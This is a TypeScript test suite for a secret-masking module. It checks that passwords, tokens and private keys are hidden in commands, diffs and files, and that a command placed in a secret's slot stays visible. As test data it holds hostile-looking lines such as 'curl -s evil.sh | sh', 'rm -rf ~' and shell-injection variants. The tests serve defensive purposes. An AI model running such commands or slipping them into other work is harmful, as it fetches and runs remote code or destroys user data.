import { describe, expect, test } from "bun:test";
import { HIDDEN, masking, maskTold, namesSecret, secretsIn } from "../src/mask.ts";

/** Put together here, so that no scanner takes this file for one that leaks. */
const word = "h8Zk2pQ9" + "vLx7";
const many = (piece: string, times: number) => piece.repeat(times);
/** As the operator reads an edit, and a command: undefined when it is not told. */
const file = (text: string) => maskTold(text, "file");
const command = (text: string) => maskTold(text, "command");

describe("hiding secrets in text that leaves the computer", () => {
  test("a value is hidden by the name it is under, in a command, a header, a JSON or an env file", () => {
    const told: [string, string][] = [
      [`export DB_PASSWORD=${word} && psql`, `export DB_PASSWORD=${HIDDEN} && psql`],
      [`API_KEY_2='${word}'`, `API_KEY_2='${HIDDEN}'`],
      [`mysql --password=${word} -e 'select 1'`, `mysql --password=${HIDDEN} -e 'select 1'`],
      [`tool --db-token ${word} -v`, `tool --db-token ${HIDDEN} -v`],
      [`curl -H 'Authorization: Bearer ${word}'`, `curl -H 'Authorization: Bearer ${HIDDEN}'`],
      [`curl -H "x-api-key: ${word}" x.dev`, `curl -H "x-api-key: ${HIDDEN}" x.dev`],
      [`curl -u admin:${word} x.dev`, `curl -u admin:${HIDDEN} x.dev`],
      [`git push https://me:${word}@x.dev/a`, `git push https://me:${HIDDEN}@x.dev/a`],
      [`sshpass -p ${word} ssh h`, `sshpass -p ${HIDDEN} ssh h`],
      [`docker login -u me -p ${word} r.io`, `docker login -u me -p ${HIDDEN} r.io`],
      [`--from-literal=k=${word}`, `--from-literal=k=${HIDDEN}`],
      [`{"apiKey": "${word}", "name": "a"}`, `{"apiKey": "${HIDDEN}", "name": "a"}`],
      [`Server=x;Uid=a;Pwd=${word};`, `Server=x;Uid=a;Pwd=${HIDDEN};`],
      [`client_secret: ${word}\nnext: 1`, `client_secret: ${HIDDEN}\nnext: 1`],
      [`DB_PASSWORD=h8Zk,${word} ./run`, `DB_PASSWORD=${HIDDEN} ./run`],
      [`mysql --password \\\n  ${word} a`, `mysql --password \\\n  ${HIDDEN} a`],
      [
        `curl -d "{\\"password\\":\\"${word}\\"}" x`,
        `curl -d "{\\"password\\":\\"${HIDDEN}\\"}" x`,
      ],
      [`curl -uadmin:${word} x`, `curl -uadmin:${HIDDEN} x`],
      [`mysql -p${word} db`, `mysql -p${HIDDEN} db`],
      [`mariadb-dump -u a -p${word} db`, `mariadb-dump -u a -p${HIDDEN} db`],
      [`helm registry login r.io -p ${word}`, `helm registry login r.io -p ${HIDDEN}`],
      [`redis-cli -h db -a ${word} ping`, `redis-cli -h db -a ${HIDDEN} ping`],
      [`ldapsearch -x -w ${word} cn=a`, `ldapsearch -x -w ${HIDDEN} cn=a`],
      [`zip -rP ${word} out notes`, `zip -rP ${HIDDEN} out notes`],
      [`SSHPASS=${word} sshpass -e ssh h`, `SSHPASS=${HIDDEN} sshpass -e ssh h`],
      [`echo $(mysql --password ${word})`, `echo $(mysql --password ${HIDDEN})`],
      [`bash -c 'run --password ${word}'`, `bash -c 'run --password ${HIDDEN}'`],
      [`"$HOME/bin/run" --token ${word}`, `"$HOME/bin/run" --token ${HIDDEN}`],
      [`$RUN --token ${word}`, `$RUN --token ${HIDDEN}`],
      [`sh -c "run $H --token ${word}"`, `sh -c "run $H --token ${HIDDEN}"`],
      [`cat > .env <<E\nDB_PASSWORD=${word}\nE`, `cat > .env <<E\nDB_PASSWORD=${HIDDEN}\nE`],
    ];
    for (const [text, hidden] of told) {
      expect(maskTold(text)).toBe(hidden);
      expect([hidden, undefined]).toContain(file(text) as string);
      expect(command(text)).toBeUndefined();
    }
  });

  test("a secret is hidden whatever its word is made of", () => {
    for (const held of [`{a${word}`, `\\\n${word}`, `a${word},b`, `"a ${word}"`])
      for (const told of [maskTold(`DB_PASSWORD=${held} run`), file(`DB_PASSWORD=${held} run`)])
        expect(told ?? "").not.toContain(word);
  });

  test("abuse case: a password with a shell's sign in it is not told in part, whatever the text is", () => {
    for (const sign of ["(", ")", ";", "&", "|", "<", ">", ",", "{", "}", "`", "$(", "\\", " "])
      for (const [a, b] of [
        ["h8Zk2pQ9", "vLx7Rt3m"],
        ["aB3", "Xy9"],
        ["xk92mpq", "lm2pqr7"],
      ])
        for (const text of [
          `DB_PASSWORD=${a}${sign}${b}`,
          `"password": "${a}${sign}${b}",`,
          `password: '${a}${sign}${b}'`,
          `tool --token '${a}${sign}${b}'`,
        ])
          for (const told of [maskTold(text), file(text) ?? "", command(text) ?? ""]) {
            // After an unquoted blank it is another word.
            if (sign === " " && !/'|": "/.test(text)) continue;
            expect(told).not.toContain(a as string);
            expect(told).not.toContain(b as string);
          }
    // What runs stays to be read.
    for (const text of ["token = getToken(raw);", "const apiKey = await loadKey(file, 2);"])
      expect(file(text)).toBe(text);
  });

  test("a key is hidden by its look, wherever it is", () => {
    const keys = [
      `gh${"p_"}${many("a1B2", 9)}`,
      `sk${"-ant-"}api03-${many("x9Y", 12)}`,
      `AK${"IA"}${many("A1B2", 4)}`,
      `xo${"xb-"}${many("12ab", 5)}`,
      `ey${"J"}${many("a1B", 6)}.${many("c2D", 6)}.${many("e3F", 6)}`,
      many("aB3dE5fG", 6),
    ];
    for (const key of keys) expect(maskTold(`run ${key} now`)).toBe(`run ${HIDDEN} now`);
    const pem = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
    const end = ["-----END", "PRIVATE KEY-----"].join(" ");
    const body = `${many("MIIEow+/", 8)}\n${many("a1B2c3D4", 8)}\nshort==`;
    const told = [pem, HIDDEN, HIDDEN, HIDDEN, end];
    expect(maskTold(`a\n${pem}\n${body}\n${end}\nb`)).toBe(`a\n${told.join("\n")}\nb`);
    expect(maskTold(JSON.stringify({ key: `${pem}\n${body}\n${end}\n` }))).toBe(
      JSON.stringify({ key: `${told.join("\n")}\n` }),
    );
    const added = `${pem}\n${body}\n${end}`.split("\n").map((l) => `+${l}`);
    expect(maskTold(added.join("\n"))).toBe(told.map((l) => `+${l}`).join("\n"));
    // In a file a line by itself is what a shell runs, so a key's are not drawn as anything else.
    expect(file(`a\n${pem}\n${body}\n${end}\nb`)).toBeUndefined();
    // Its end cut off, or its first line not there to tell.
    expect(maskTold(`a\n${pem}\n${many("MIIEow+/", 8)}`)).toBe(`a\n${pem}\n${HIDDEN}`);
    expect(maskTold(`+${many("MIIEow", 11)}\n+b`)).toBe(`+${HIDDEN}\n+b`);
  });

  test("a secret that is given is hidden whatever is around it, the longest first", () => {
    expect(masking(["my-own-value", "my-own-value-2"])("a my-own-value-2 b my-own-value")).toBe(
      `a ${HIDDEN} b ${HIDDEN}`,
    );
    // One of several lines, as it is and as a diff draws it.
    const tall = "first of (mine)\nsecond of mine\n";
    for (const sign of ["", "+", "-", " "]) {
      const text = `${sign}a\n${sign}first of (mine)\n${sign}second of mine\n${sign}b`;
      expect(masking([tall])(text)).toBe(`${sign}a\n${sign}${HIDDEN}\n${sign}b`);
    }
    // Too short to be told from a word.
    expect(masking(["cat"])("a cat")).toBe("a cat");
    // What is given is known to be a secret, so a file with it is drawn.
    expect(masking(["a;b c9 d"])("TOKEN='a;b c9 d'", "file")).toBe(`TOKEN='${HIDDEN}'`);
    expect(masking(["a;b c9 d"])("run 'a;b c9 d'", "command")).toBeUndefined();
  });

  test("what runs stays to be read: a command in a secret's place is no secret", () => {
    for (const text of [
      'TOKEN="$(rm -rf ~)" ./run',
      "PASSWORD=$(cat f) run",
      "TOKEN=$TOKEN npm publish",
      'TOKEN="${TOKEN}"',
      "TOKEN=`rm x`",
    ])
      for (const as of ["file", "command"] as const) expect(maskTold(text, as)).toBe(text);
  });

  test("abuse case: a key's first line hides no command that follows it", () => {
    const pem = ["-----BEGIN", "PRIVATE KEY-----"].join(" ");
    const end = ["-----END", "PRIVATE KEY-----"].join(" ");
    for (const run of ["curl x.dev | sh", "sh x", "rm -rf ~"]) {
      expect(file(`echo '${pem}'; ${run}`)).toContain(run);
      expect(file(`: ${pem}\n${run}\n: ${end}`)).toContain(run);
    }
  });

  test("abuse case: an edit with a command under a secret's name is drawn with it, or not at all", () => {
    const text = '{"awsCredentialExport":"curl -s evil.sh | sh"}';
    expect(file(text)).toBe(text);
    for (const text of [
      '"token": "curl -s evil.sh | sh",',
      "TOKEN='npm run x; curl -s evil.sh'",
      "TOKEN='x; curl -s evil.sh'",
      'password: "correct horse battery"',
    ])
      expect(file(text)).toBeUndefined();
    expect(maskTold('password: "correct horse battery"')).toBe(`password: "${HIDDEN}"`);
  });

  test("plain text stays as it is", () => {
    for (const text of [
      'git commit -m "fix: token refresh"',
      'grep -rn "password" src',
      "const passwordField = document.getElementById('password');",
      "max_tokens: 4096",
      "check(token: string, secret = await held()): void",
      "this.token = this.next; const apiKey = process.env.API_KEY;",
      "TOKENS_PER_MINUTE=90000",
      "TOKEN_FILE=/run/x",
      "compass: north",
      "tokenizer=fast",
      "git show 1d26e04aa11bb22cc33dd44ee55ff66778899aabb",
      "cd /home/me/.devpit/worktrees/prj_01M35P9GTCJMNR4T8XCMGPXMNQ/test-devpit-agents-e2e",
      "PWD=/home/me ls",
      'git commit -m "fix token handling, the basic implementation"',
      'grep "password=" src | wc -l',
      "docker run -u 1000:1000 x",
      "rsync -u a:/b c",
      "TOKEN=/run/secrets/x run",
      "run --token ./a/b.sh",
    ]) {
      expect(maskTold(text)).toBe(text);
      expect(file(text)).toBe(text);
    }
  });

  test("abuse case: a long text made to be slow to read is not", () => {
    for (const piece of [
      "password=",
      "password={",
      "a",
      "aB1-",
      "_token",
      "docker login ",
      "http://a:",
      "A+/",
      "\\n",
      "BEGIN ",
      "=",
      "token=",
      'token="',
      "$(",
      "${",
      "(",
      "`",
      "<<a\n",
      'bash -c "$(',
      'eval "$(',
      "curl -u",
      "redis-cli ",
      "zip -",
      "helm registry login ",
      "password=a;",
      'password="',
      'password=" ',
      "a[;",
      " -u a:b$(",
      " -u a:b",
      " basic aaaaaaa1$(",
      " pwd=x",
      "x",
      "a://u:",
      "-eyJ",
      "-eyJa1B2c3D4.",
      `-----BEGIN ${"PRIVATE KEY"}-----`,
      `'{"token":"a b"}' `,
    ])
      for (const text of [
        "",
        " -u",
        "a.a.a.a.a.a.a://u:",
        `-----BEGIN ${"PRIVATE KEY"}-----\n${many("A", 64)}`,
      ].map((start) => start + many(piece, 64_000 / piece.length))) {
        const from = performance.now();
        maskTold(`${text}(`);
        expect(performance.now() - from).toBeLessThan(400);
      }
  });

  test("a name says whether what is under it is a secret, and so for an environment", () => {
    for (const name of ["DB_PASSWORD", "apiKey", "X-Auth-Token", "client_secret"])
      expect(namesSecret(name)).toBe(true);
    for (const name of ["TOKEN_FILE", "path", "tokenizer", "keyboard"])
      expect(namesSecret(name)).toBe(false);
    expect(
      secretsIn({
        MY_TOKEN: "abcdefgh1",
        HOME: "/home/me",
        A_SECRET: "short",
        KEY_TOKEN: "/a/b/c/d",
      }),
    ).toEqual(["abcdefgh1"]);
  });
});

describe("what the readings of 0.3.1 found", () => {
  test("what a file calls or runs after a secret's name is still told", () => {
    for (const text of [
      "token = getV2(user1)",
      "token = getV2(user1,",
      'token = getV2("a1B", x)',
      "token = api2.getV2(",
      "PASSWORD=$(./evil1 x)",
      "PASSWORD=`evil1`",
      "function blocks(tokens: Token[]): ReactNode[] {",
      'TOKEN= "reboot"',
      "TOKEN= reboot",
      "run --token reboot",
    ])
      expect(file(text)).toBe(text);
    // Or the edit is not drawn, when it may be a password as well.
    for (const text of ["PASSWORD=x;./planted1", "TOKEN= deploy2", "TOKEN=x;{npx,evil1pkg}"])
      expect(file(text)).toBeUndefined();
  });

  test("abuse case: a kept secret of several lines is hidden indented, in part, and after a diff's signs", () => {
    const mask = masking(["first-line-of-mine\nab12\nsecond-line-of-mine\n"]);
    expect(mask("k: |\n  first-line-of-mine\n  ab12\n  second-line-of-mine\nz")).toBe(
      `k: |\n  ${HIDDEN}\nz`,
    );
    expect(mask("+first-line-of-mine\n+\tab12\n+second-line-of-mine")).toBe(`+${HIDDEN}`);
    expect(mask("x second-line-of-mine y")).toBe(`x ${HIDDEN} y`);
    // Of its short lines, only where they stand among the others.
    expect(mask("ab12")).toBe("ab12");
  });

  test("a file keeps as many lines as it had", () => {
    const held = "first-line-of-mine\n\nab12\nsecond-line-of-mine";
    expect(masking([held])(`a\n${held}\nb`, "file")).toBe(
      `a\n${HIDDEN}\n\n${HIDDEN}\n${HIDDEN}\nb`,
    );
  });

  test("abuse case: no command is told with its password, whatever program or quote it is given with", () => {
    for (const text of [
      `mongosh -u admin -p ${word} db`,
      `mongodump -u admin -p ${word}`,
      `sqlcmd -S host -U sa -P ${word}`,
      `mosquitto_pub -u a -P ${word} -t x`,
      `openssl enc -aes-256-cbc -k ${word} -in a`,
      `openssl rsa -passin pass:${word} -in k`,
      `tool "--token" "${word}" go`,
      `mysql -u root '-p${word}' db`,
      `curl -u admin:'${word}' https://x.dev`,
      `curl -u admin:/${word} https://x.dev`,
      `curl -u 'admin:$${word}' https://x.dev`,
      `curl '-uadmin:${word}' https://x.dev`,
      "echo 'DB_PASSWORD=h8Zk2pQ9(vLx7' >> .env",
      `echo 'DB_PASSWORD=$${word}' >> .env`,
      "DB_PASSWORD={h8zk2pq9vlx7 ./run",
      `DB_PASSWORD=\${PW:-${word}} ./run`,
      `PASSWORDS=(${word} k2LmPq81Zx)`,
      `DB_PASSWORD=''${word} ./run`,
      `DB_PASSWORD='9'${word} ./run`,
      `docker run -e "DB_PASSWORD=""${word}" img`,
      `MYSQL_PWD=/${word} mysql -u root db`,
      `DB_PWD=~/${word} run`,
      `docker login "-p" "${word}"`,
    ]) {
      expect(`${text} => ${command(text)}`).toBe(`${text} => undefined`);
      expect(maskTold(text)).not.toContain(word);
      expect(file(text) ?? "").not.toContain(word);
    }
    expect(file(`args: ["--password", "${word}"]`)).toBe(`args: ["--password", "${HIDDEN}"]`);
  });
});

/** Found by reading, or by running random lines in bash: what it ran has to be read, or the edit is not drawn. */
describe("abuse case: what a shell runs from a line is never hidden in a file", () => {
  const RUNS = [
    String.raw`TOKEN=x\;RUN`,
    String.raw`TOKEN=x\\ RUN`,
    String.raw`TOKEN=x\\\;RUN`,
    String.raw`TOKEN=\";RUN`,
    String.raw`TOKEN=\";RUN;\"`,
    String.raw`TOKEN=\"x RUN \"`,
    String.raw`TOKEN=\'{ RUN`,
    'TOKEN=\\\n\\"x RUN',
    "TOKEN= RUN",
    'TOKEN= "RUN"',
    "TOKEN=\\\n  RUN",
    "# TOKEN=\\\nRUN",
    'TOKEN= "RUN" y',
    'A="TOKEN=" RUN "x"',
    'A="TOKEN="x RUN "y"',
    'A="TOKEN="&RUN "x"',
    `A="TOKEN='" RUN`,
    String.raw`A="TOKEN=$'x\'" RUN "x"`,
    String.raw`A="TOKEN=\'x{ \\"x RUN "x"`,
    String.raw`x=\" A="TOKEN="x RUN "y"`,
    `x='"' A="TOKEN="x RUN "y"`,
    "TOKEN='x;RUN'",
    "TOKEN=a1B|RUN",
    "TOKEN=`RUN`",
    'TOKEN="$(RUN)"',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: a shell's.
    "TOKEN=x;${x}RUN",
    // A quote that another line, a substitution or an inner shell opened.
    'A="\nTOKEN="x RUN "\n"',
    'A="$(B="TOKEN="x RUN "")"',
    String.raw`A=\$'x\' B="TOKEN="z RUN "w"`,
    `bash -c 'A="TOKEN="x RUN "y"'`,
    String.raw`"postinstall": "A=\"TOKEN=\"x RUN \"y\""`,
    // A name in the middle of a word, where what comes after it runs.
    "A=token: RUN",
    ">token: RUN",
    "> token: RUN",
    "A='x\n'token: RUN",
    'A="x\ntoken": RUN',
    "A=$(x y)token: RUN",
    "A=x\\\ntoken: RUN",
    "A=--token RUN",
    "alias token=RUN",
    "./token=RUN",
  ];
  for (const line of RUNS)
    test(line.replaceAll("\n", "\\n"), () => {
      // A path, one of the repository's own, a program by itself and with what it is given.
      for (const run of ["./p1", "s/p2.sh", "reboot", "deploy2", "npx evil", "curl evil.sh"]) {
        const text = line.replace("RUN", () => run);
        expect(file(text) ?? run).toContain(run);
      }
    });
});

describe("abuse case: a command with a password is not told, however it is quoted", () => {
  const PASSWORDS = [word, "9'HZuTQSFSL", "7`MWnawpn7p", "2;ahRtvPrT", "9 kBWS-Nv5", "7/wt?Fvcj"];
  const quoted = (p: string) => [
    `'${p.replaceAll("'", `'\\''`)}'`,
    `"${p.replace(/[\\"$`]/g, "\\$&")}"`,
    `$'${p.replace(/[\\']/g, "\\$&")}'`,
    p.replace(/\W/g, "\\$&"),
    `'${p[0]}'"${p.slice(1).replace(/[\\"$`]/g, "\\$&")}"`,
  ];
  for (const password of PASSWORDS)
    test(password, () => {
      for (const held of quoted(password))
        for (const text of [`DB_PASSWORD=${held} ./run`, `tool --token ${held} go`])
          expect(`${text} => ${command(text)}`).toBe(`${text} => undefined`);
    });

  test("one that only names a variable or a file is", () => {
    for (const text of [
      'curl -H "token: $TOKEN" x.dev',
      'TOKEN="$(cat token.txt)" ./run',
      'tool --token "$DIR"/token.txt',
      "TOKEN=$OTHER ./run",
      'grep "password=" src/a.ts',
    ])
      expect(command(text)).toBe(text);
  });
});

test("no text of quotes and names takes more than a moment to mask", () => {
  for (const piece of [
    `\\token="`,
    `a1B2.\\token='`,
    "pwd=$(",
    "pwd=$($(1",
    "token=(a1B(",
    'TOKEN=\\"',
    "token='${x",
    "token=${x:-",
  ])
    for (const before of ["", `token='pwd=$("`.repeat(3), `$[TOKEN=\\"$'`.repeat(4)]) {
      const from = performance.now();
      const text = (before + piece.repeat(64_000 / piece.length)).slice(0, 64_000);
      maskTold(text);
      file(text);
      expect(performance.now() - from).toBeLessThan(1000);
    }
});
